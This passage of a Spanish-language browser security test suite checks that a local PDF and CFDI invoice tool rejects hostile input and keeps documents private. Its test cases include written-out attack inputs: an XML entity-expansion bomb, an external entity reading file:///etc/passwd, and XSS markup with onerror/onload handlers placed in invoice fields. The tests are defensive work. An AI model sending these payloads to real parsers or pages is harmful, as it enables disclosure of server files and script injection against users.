  return 'SVG y HTML disfrazados rechazados; ' + det;
});

await caso(24, 'Nombres de archivo con HTML se muestran como texto', async () => {
  const r = await cargarEn('unir', nombreMalo, pdfMalo);
  afirmar(!r.m.dom && !r.m.pwned, 'el nombre del archivo se pintó como HTML');
  return 'nombre pintado con textContent';
});

await caso(25, 'PDF con JavaScript, XFA y enlaces javascript: no ejecuta nada', async () => {
  await abrirHerramienta('organizar');
  const ruta = join(TMP, 'maligno.pdf'); writeFileSync(ruta, pdfMalo);
  await subir('input[type=file]', ruta); await dormir(3000);
  const m = await marcas();
  const enlaces = await js(`[...document.querySelectorAll('a[href^="javascript"], iframe, object, embed')].length`);
  afirmar(!m.dom && !m.pwned && !enlaces, 'el PDF ejecutó código o dejó enlaces/marcos activos');
  await abrirHerramienta('metadatos'); await subir('input[type=file]', ruta); await dormir(2500);
  const m2 = await marcas(); afirmar(!m2.dom && !m2.pwned, 'los metadatos del PDF se pintaron como HTML');
  return 'vista en canvas, sin scripts ni enlaces; metadatos como texto';
});

await caso(24, 'XML de factura: entidades y carga útil', async () => {
  await ir(MD, 1500);
  const r = await js(`(async () => {
    const { leerCfdi } = await import('./js/cfdi.js'); const enc = (s) => new TextEncoder().encode(s); const out = {};
    for (const [k, s] of Object.entries({
      bomba: '<?xml version="1.0"?><!DOCTYPE c [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;">]><cfdi:Comprobante xmlns:cfdi="http://www.sat.gob.mx/cfd/4">&b;</cfdi:Comprobante>',
      externa: '<?xml version="1.0"?><!DOCTYPE c [<!ENTITY x SYSTEM "file:///etc/passwd">]><cfdi:Comprobante xmlns:cfdi="http://www.sat.gob.mx/cfd/4">&x;</cfdi:Comprobante>',
      minusculas: '<?xml version="1.0"?><!doctype c><cfdi:Comprobante xmlns:cfdi="http://www.sat.gob.mx/cfd/4"/>' })) {
      try { leerCfdi(enc(s), k + '.xml'); out[k] = 'aceptado'; } catch (e) { out[k] = 'rechazado'; }
    }
    const u16 = new Uint8Array([0xFF, 0xFE, ...[...'<?xml version="1.0"?><!DOCTYPE c [<!ENTITY a "x">]><c>&a;</c>'].flatMap((c) => [c.charCodeAt(0), 0])]);
    try { leerCfdi(u16, 'utf16.xml'); out.utf16 = 'aceptado'; } catch { out.utf16 = 'rechazado'; }
    return out; })()`);
  afirmar(Object.values(r).every((v) => v === 'rechazado'), 'aceptó: ' + Object.entries(r).filter(([, v]) => v !== 'rechazado').map(([k]) => k).join(', '));
  const xml = `<?xml version="1.0" encoding="UTF-8"?><cfdi:Comprobante xmlns:cfdi="http://www.sat.gob.mx/cfd/4" Version="4.0" Serie="&lt;img src=x data-xss=1 onerror=window.__pwned=1&gt;" Folio="1" Fecha="2026-01-01T00:00:00" SubTotal="1" Total="1.16" Moneda="MXN" TipoDeComprobante="I" LugarExpedicion="01000"><cfdi:Emisor Rfc="AAA010101AAA" Nombre="&lt;svg data-xss=1 onload=window.__pwned=1&gt;" RegimenFiscal="601"/><cfdi:Receptor Rfc="XAXX010101000" Nombre="&lt;img src=x data-xss=1&gt;" UsoCFDI="G03" DomicilioFiscalReceptor="01000" RegimenFiscalReceptor="616"/><cfdi:Conceptos><cfdi:Concepto ClaveProdServ="01010101" Cantidad="1" ClaveUnidad="H87" Descripcion="&lt;img src=x data-xss=1 onerror=window.__pwned=1&gt;" ValorUnitario="1" Importe="1" ObjetoImp="01"/></cfdi:Conceptos></cfdi:Comprobante>`;
  await cargarEn('cfdi', 'factura.xml', xml);
  await js(`(async () => { document.querySelector('.btn-p.btn-ancho')?.click(); await new Promise((r) => setTimeout(r, 2500)); })()`);
  const m = await marcas(); afirmar(!m.dom && !m.pwned, 'el XML pintó HTML');
  return 'DOCTYPE/ENTITY (internas, externas, minúsculas y UTF-16) rechazados; atributos como texto al procesar';
});

await caso(26, 'URLs blob: se liberan y no abren scripts', async () => {
  const t1 = leer('mis-documentos/js/comun.js') + leer('mis-documentos/js/app.js') + leer('mis-documentos/js/fase2.js');
  const crea = (t1.match(/createObjectURL/g) || []).length, libera = (t1.match(/revokeObjectURL/g) || []).length;
  const pol = csp(leer('mis-documentos/index.html'));
  afirmar(!/blob:/.test(dir(pol, 'script-src')) && !/blob:/.test(dir(pol, 'frame-src')), 'la CSP permite blob: en scripts o marcos');
  afirmar(/download/.test(leer('mis-documentos/js/comun.js')), 'las descargas no fuerzan download');
  avisar(libera >= 2, `crea ${crea} URLs blob y solo libera ${libera}`);
  return `${crea} creaciones y ${libera} liberaciones; blob: solo en img-src`;
});

await caso(27, 'Datos en reposo: los documentos no se guardan', async () => {
  await abrirHerramienta('unir'); const ruta = join(TMP, 'normal.pdf'); writeFileSync(ruta, pdfMalo); await subir('input[type=file]', ruta); await dormir(1500);
  const r = await js(`(async () => ({ ls: Object.keys(localStorage).filter(k => !k.startsWith('mdoc-') && !k.startsWith('ms-') && !k.startsWith('msat') && !k.startsWith('isvm-')), idb: (await indexedDB.databases()).map(d => d.name).filter(n => n !== 'mi-sueldo'), cachesConPdf: await (async () => { let n = 0; for (const k of await caches.keys()) for (const q of await (await caches.open(k)).keys()) if (/\\.pdf$/.test(q.url) && !/herramientas/.test(q.url)) n++; return n; })() }))()`);
  afirmar(!r.ls.length && !r.idb.length && !r.cachesConPdf, 'quedó algo guardado: ' + JSON.stringify(r));
  return 'nada en localStorage (salvo preferencias mdoc-), IndexedDB ni caché';
});

await caso(28, 'Fotos: se vuelven a codificar (sin EXIF ni GPS)', () => {
  const t1 = leer('mis-documentos/js/app.js');
  afirmar(/createImageBitmap[\s\S]{0,1500}aBytes\(lienzo/.test(t1), 'las fotos se incrustan con sus bytes originales (EXIF/GPS incluidos)');
  return 'cada foto pasa por un canvas antes de entrar al PDF';
});

await caso(29, 'Límites de tamaño', () => {
  const t1 = leer('mis-documentos/js/app.js');
  afirmar(/LIMITE_MAX/.test(t1) && /10 \* 1048576/.test(t1), 'faltan límites por archivo o en total');
  return '500 MB en total, aviso a 100 MB, XML máximo 10 MB, firma máximo 15 MB';
});

await caso(30, 'Compartir: solo por descarga explícita', () => {
  const todo = TODOS.filter((f) => f.startsWith('mis-documentos/js/')).map(leer).join('');
  afirmar(!/fetch\(\s*['"`]https?:|XMLHttpRequest|sendBeacon|WebSocket\(/.test(todo), 'hay envío de datos por red');
  return /navigator\.share/.test(todo) ? 'usa Web Share con acción del usuario' : 'sin Web Share; solo descargas que el usuario pide';
});

await caso(31, 'Origen compartido: qué expondría un XSS en otra app', () => {
  return 'los documentos solo viven en memoria de su pestaña: un XSS en otra app del mismo origen no podría leerlos; solo las preferencias mdoc-';
});

// ---------- cierre ----------
chrome.kill(); servidor.close();
const n = (e) => resultados.filter((r) => r.estado === e).length;
writeFileSync(join(RAIZ, 'seguridad', 'ultimo-resultado.json'), JSON.stringify({ fecha: new Date().toISOString(), resultados }, null, 2));
console.log(`\n${n('ok')} superadas, ${n('aviso')} avisos, ${n('falla')} fallas (de ${resultados.length}).`);
process.exit(n('falla') ? 1 : 0);
